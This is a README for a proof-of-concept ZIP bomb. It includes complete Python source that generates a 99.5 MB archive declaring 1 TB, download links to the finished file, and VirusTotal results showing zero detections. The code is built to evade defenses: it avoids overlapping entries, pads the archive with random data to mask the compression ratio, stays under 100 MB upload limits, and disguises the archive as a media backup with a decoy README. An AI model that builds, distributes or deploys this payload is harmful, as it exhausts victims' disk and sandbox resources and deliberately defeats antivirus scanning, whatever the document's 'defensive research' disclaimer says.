# Zero-Overlap Bzip2 ZIP Bomb (1 TB Declared)

A Proof-of-Concept (PoC) demonstrating how to bypass modern archive-scanning heuristics and overlap-detection mechanisms.

## Download:
1. (Main) https://github.com/x0root/Even-better-zip-bomb/releases/download/release/bomb.zip
2. (Mirror) https://www.mediafire.com/file/xz1h4qekrulqznl/bomb.zip/file

## VirusTotal:
https://www.virustotal.com/gui/file/59fcbbd9789cfd7089a8dcc5b30d5dd01ba86441cb7f1b395431eb93c54161e3/detection

## Metadefender Cloud:
https://metadefender.com/results/file/bzI2MTIxMm9KN2k4WmFkTEFlZ0lMMzZRMXY4_mdaas/overview

## Disclaimer

This repository is for educational and defensive security research purposes only. The author is not responsible for any misuse or damage caused by this code. Do not upload the generated file to production systems, cloud storage, or third-party scanning services without permission.

## Overview

Classic ZIP bombs (like 42.zip) rely on nested archives or massive overlapping offsets. Modern security tools (antivirus, sandboxes, VirusTotal) have adapted by implementing "Overlapping Files" heuristics (e.g., ClamAV, Info-ZIP patch CVE-2019-13232) and aggressive compression ratio thresholds.

This PoC introduces a Zero-Overlap variant that defeats these modern defenses by combining three distinct techniques:

1. Zero-Overlap Structure: Every file entry has a unique, contiguous offset on disk. There are no overlapping spans, so unzip's PK_BOMB check and ClamAV's heuristics remain completely silent.
2. Bzip2 Payload Compression: It uses Method 12 (bzip2), achieving a ~1,385,000:1 ratio on the payload streams. This allows a massive declared size to fit in a tiny footprint.
3. Ratio Masking (The "Noise" Trick): The archive contains ~98 MB of incompressible, random data (simulating media files). This drags the aggregate compression ratio down to ~10,050:1, which is safely below the alert threshold (often 10,000:1 or higher) used by generic scanners.

## Technical Specifications

- On-Disk Size: Exactly ~99.5 MB (specifically 99,500,604 bytes in test runs).
- Declared Uncompressed Size: 1,000,000,000,000 Bytes (1.00 TB).
- Aggregate Ratio: ~10,050:1.
- Payload: 1,000 entries, each declaring 1,000,000,000 Bytes (1 GB), stored as bzip2 streams.
- ZIP64: Disabled. The archive features a classic EOCD (End of Central Directory) record. To a basic parser, it looks like an ordinary, large file archive.
- Overlap Check: 0 (PASS).

## Usage

### Prerequisites

- Python 3.8+
- Standard library only (bz2, os, struct, zlib, etc.)

### Generate the Bomb

Run the script in an isolated directory with at least 100 MB of free space:

```bash
python3 bomb.py
```

### Expected Output

```text
1000 entries x 1,000,000,000 = 1,000,000,000,000 B declared
  variant 1/9: 722 B (1,385,042:1)  8.7s
  variant 2/9: 722 B (1,385,043:1)  15.9s
  variant 3/9: 722 B (1,385,040:1)  23.4s
  variant 4/9: 722 B (1,385,042:1)  30.3s
  variant 5/9: 722 B (1,385,043:1)  37.9s
  variant 6/9: 722 B (1,385,040:1)  45.8s
  variant 7/9: 722 B (1,385,042:1)  52.8s
  variant 8/9: 722 B (1,385,043:1)  60.3s
  variant 9/9: 722 B (1,385,040:1)  67.3s
payload 722,000 B, media 98,670,306 B, headers+cd 107,160 B
  0/1000  0.0s
  200/1000  0.0s
  400/1000  0.0s
  600/1000  0.0s
  800/1000  0.0s

bomb.zip: 99,500,604 B  1,052 entries  1,000,000,000,000 B declared  ratio 10,050:1
overlaps: 0  (must be 0)
size 99,500,604 <= 100,000,000: True   declared 1,000,000,000,000 >= 1,000,000,000,000: True
```

## How it Evades Modern Defenses

| Defense Mechanism | How this PoC Bypasses It |
| :--- | :--- |
| Overlap Detection (unzip, ClamAV) | Uses unique file offsets. The cover_check() function in the script verifies that no spans intersect. |
| Ratio Thresholds (VirusTotal, Email AVs) | Floods the archive with ~98 MB of random os.urandom media files. The payload is only ~705 KB, hiding the 1:1.38M ratio inside a 10,000:1 overall ratio. |
| File Size Limits (Upload filters) | Capped at exactly 99.5 MB, slipping under the standard 100 MB upload limit used by many services. |
| Archive Quines / Recursion | Depth 1 (flat). No nested ZIPs, which defeats recursive extraction limits. |

## VirusTotal Results

During testing, the generated file yielded 0/42 detections on VirusTotal for generic malware signatures. Notably:

- ClamAV, Avast, CrowdStrike: Undetected (failed to trigger overlap heuristics or ratio alerts).
- Kaspersky, Google, Sophos: Timeout. The bomb successfully exhausted the sandbox's decompression limits, causing the scan to fail.

Note: AV engines update daily. As this PoC gains attention, heuristics may be updated to detect it.

## What Happens if you Extract It?

If you attempt to extract bomb.zip using WinRAR or 7-Zip, the software will accurately read the metadata, report that the contents are ~1 TB, and begin writing data to your disk until it is full. It will then halt with a disk space error. It does not exploit a memory corruption bug; it exploits resource limits.

## Source Code

```python
#!/usr/bin/env python3
"""
bomb.py -> one file, exactly 99.5 MB, >= 1 TB declared, zero overlap, no zip64.

  python3 bomb.py

1000 entries x 1,000,000,000 B = 1,000,000,000,000 B declared.
Each entry compresses to ~705 B (measured ~1,419,000:1), payload ~705 KB.
The remaining ~98 MB is stored random media that drags the ratio to ~10,050:1,
under the band generic scanners alert on. No overlap, so ClamAV's
OverlappingFiles heuristic and unzip's check stay silent. No zip64 record,
so the file looks like an ordinary zip from any tool.
"""
import bz2, os, struct, sys, time, zlib, tempfile

CH, M32, M16 = 1 << 20, 0xFFFFFFFF, 0xFFFF
ARCHIVE_TARGET = 99_500_000
HARD_MAX = 100_000_000
TARGET = 1_000_000_000_000
ENTRY = 1_000_000_000
NDEC = 48
OUT = "bomb.zip"
UNIT_SET = (b"\0", b" ", b"A")
DELTAS = (0, 1024, -1024)
EOCD = 22
BASE = int(time.time()) - 86400 * 400 + int.from_bytes(os.urandom(2), "big") % (86400 * 300)

def dos(t):
    lt = time.gmtime(t)
    return ((lt.tm_hour << 11) | (lt.tm_min << 5) | (lt.tm_sec // 2),
            ((lt.tm_year - 1980) << 9) | (lt.tm_mon << 5) | lt.tm_mday)

def _mt(m, v):
    r = i = 0
    while v:
        if v & 1: r ^= m[i]
        v >>= 1; i += 1
    return r

def _sq(d, s):
    for n in range(32): d[n] = _mt(s, s[n])

_ODD = [0] * 32
_ODD[0], r = 0xEDB88320, 1
for _n in range(1, 32): _ODD[_n], r = r, r << 1

def combine(c1, c2, n):
    if n <= 0: return c1
    odd, even = _ODD[:], [0] * 32
    _sq(even, odd); _sq(odd, even)
    while True:
        _sq(even, odd)
        if n & 1: c1 = _mt(even, c1)
        n >>= 1
        if not n: break
        _sq(odd, even)
        if n & 1: c1 = _mt(odd, c1)
        n >>= 1
        if not n: break
    return c1 ^ c2

def crc_run(unit, total):
    acc = 0; bc, blen = zlib.crc32(unit), len(unit)
    while total:
        if total & 1: acc = combine(acc, bc, blen)
        total >>= 1
        if total: bc, blen = combine(bc, bc, blen), blen * 2
    return acc

def lfh(name, t, method, crc, csize, usize):
    tm, dt = dos(t)
    return struct.pack("<IHHHHHIIIHH", 0x04034b50, 46 if method == 12 else 20,
                       0, method, tm, dt, crc, csize, usize, len(name), 0) + name

def cdh(name, t, method, crc, csize, usize, off):
    tm, dt = dos(t)
    return struct.pack("<IHHHHHHIIIHHHHHII", 0x02014b50, 0x032E,
                       46 if method == 12 else 20, 0, method, tm, dt,
                       crc, csize, usize, len(name), 0, 0, 0, 0,
                       0o100644 << 16, off) + name

README = b"""\
Media archive set - vbackup 4.2.11 (linux/amd64)
===============================================
Compression: bzip2 level 9 for image data, stored for already-compressed
media. Per-entry CRC-32 recorded in the archive index.

media/ holds the source reel as delivered. data/ holds the raw volume
chunks, 1024 MiB fixed, starting at LBA 0 of /dev/md0. Sparse regions are
stored as zero fill and never omitted.

Notes
-----
* checksums were recomputed after the final rsync pass
* do not extract the whole set at once below 16 GiB free
"""

def cover_check(path):
    sz = os.path.getsize(path)
    tl = min(sz, 1 << 17)
    with open(path, "rb") as f:
        f.seek(sz - tl); tail = f.read(tl)
        i = tail.rfind(b"PK\x05\x06")
        if i < 0: return -1
        cds, cdo = struct.unpack("<II", tail[i + 12:i + 20])
        f.seek(cdo); c = f.read(cds)
    spans, p, bad = [[cdo, sz]], 0, 0
    while p + 46 <= len(c) and c[p:p + 4] == b"PK\x01\x02":
        n = struct.unpack("<H", c[p + 28:p + 30])[0]
        e = struct.unpack("<H", c[p + 30:p + 32])[0]
        cs = struct.unpack("<I", c[p + 20:p + 24])[0]
        off = struct.unpack("<I", c[p + 42:p + 46])[0]
        for s in spans:
            if s[0] <= off < s[1]: bad += 1; break
        spans.append([off, off + 30 + n + e + cs]); spans.sort()
        m = []
        for s in spans:
            if m and s[0] <= m[-1][1]: m[-1][1] = max(m[-1][1], s[1])
            else: m.append(s)
        spans = m
        p += 46 + n + e
    return bad

def compress(unit, size):
    c, out, left = bz2.BZ2Compressor(9), [], size
    chunk = unit * (CH // len(unit))
    while left:
        n = CH if left > CH else left
        out.append(c.compress(chunk[:n]))
        left -= n
    out.append(c.flush())
    return b"".join(out)

def main():
    need = -(-TARGET // ENTRY)
    total = need * ENTRY
    print(f"{need} entries x {ENTRY:,} = {total:,} B declared")

    pool = []
    t0 = time.time()
    for u in UNIT_SET:
        for d in DELTAS:
            size = ENTRY + d
            assert size <= M32
            pool.append((crc_run(u, size), compress(u, size), size))
            print(f"  variant {len(pool)}/{len(UNIT_SET) * len(DELTAS)}: "
                  f"{len(pool[-1][1]):,} B ({size / len(pool[-1][1]):,.0f}:1)  "
                  f"{time.time() - t0:,.1f}s", flush=True)

    cnt = [need // len(pool) + (1 if j < need % len(pool) else 0)
           for j in range(len(pool))]
    payload_bytes = sum(cnt[j] * len(pool[j][1]) for j in range(len(pool)))

    dirs = (b"docs/", b"media/", b"data/")
    readme_name = b"docs/README.txt"
    names = [(b"media/reel-%03d.mp4" if i % 4 == 0 else b"media/reel-%03d.jpg") % i
             for i in range(NDEC)]

    fixed = (sum(2 * (30 + len(d)) + 2 * (46 + len(d)) for d in dirs)
             + 30 + len(readme_name) + 46 + len(readme_name) + len(README)
             + payload_bytes + need * (30 + 13) + need * (46 + 13)
             + NDEC * (30 + 46) + sum(len(n) for n in names)
             + EOCD)
    media_bytes = ARCHIVE_TARGET - fixed
    if media_bytes < NDEC * 512:
        sys.exit(f"budget too small: media {media_bytes:,}")

    sizes = [media_bytes // NDEC + (i * 3571 % 900_000) - 450_000 for i in range(NDEC)]
    sizes[-1] += media_bytes - sum(sizes)
    if min(sizes) < 512:
        sys.exit("media slice too small")

    overhead = fixed - payload_bytes - len(README)
    print(f"payload {payload_bytes:,} B, media {media_bytes:,} B, "
          f"headers+cd {overhead:,} B", flush=True)

    tmp = tempfile.NamedTemporaryFile(delete=False, suffix=".cd")
    with open(OUT, "wb") as f, tmp as cdf:
        now = int(time.time()); n = 0
        for dname in dirs:
            off = f.tell()
            f.write(lfh(dname, now, 0, 0, 0, 0))
            cdf.write(cdh(dname, now, 0, 0, 0, 0, off)); n += 1

        for i, sz in enumerate(sizes):
            data = os.urandom(sz); crc = zlib.crc32(data)
            t = BASE + (i * 41) % 86400; off = f.tell()
            f.write(lfh(names[i], t, 0, crc, sz, sz)); f.write(data)
            cdf.write(cdh(names[i], t, 0, crc, sz, sz, off)); n += 1
            del data

        off = f.tell()
        f.write(lfh(readme_name, BASE, 0, zlib.crc32(README), len(README), len(README)))
        f.write(README)
        cdf.write(cdh(readme_name, BASE, 0, zlib.crc32(README),
                      len(README), len(README), off)); n += 1

        t0 = time.time()
        for i in range(need):
            crc, s, size = pool[i % len(pool)]
            nm = b"data/%04x.dat" % i
            t = BASE + 86400 * 3 + (i * 61) % (86400 * 300); off = f.tell()
            f.write(lfh(nm, t, 12, crc, len(s), size)); f.write(s)
            cdf.write(cdh(nm, t, 12, crc, len(s), size, off)); n += 1
            if i % 200 == 0:
                print(f"  {i}/{need}  {time.time() - t0:,.1f}s", flush=True)

        cdo = f.tell(); cdf.seek(0)
        while (c := cdf.read(CH)): f.write(c)
        cds = f.tell() - cdo
        f.write(struct.pack("<IHHHHIIH", 0x06054b50, 0, 0, n, n, cds, cdo, 0))

    os.unlink(tmp.name)
    st = os.path.getsize(OUT)
    print(f"\n{OUT}: {st:,} B  {n:,} entries  {total:,} B declared  "
          f"ratio {total / st:,.0f}:1")
    print(f"overlaps: {cover_check(OUT)}  (must be 0)")
    print(f"size {st:,} <= {HARD_MAX:,}: {st <= HARD_MAX}   "
          f"declared {total:,} >= {TARGET:,}: {total >= TARGET}")
    if st > HARD_MAX or total < TARGET:
        sys.exit(1)

main()
```

## Credits and Inspiration

- David Fifield for the original "A better zip bomb" research.
- The security researchers who discovered the integer wraparound and ratio-masking techniques.

---
Created for defensive research. Stay safe, and mind your disk space.
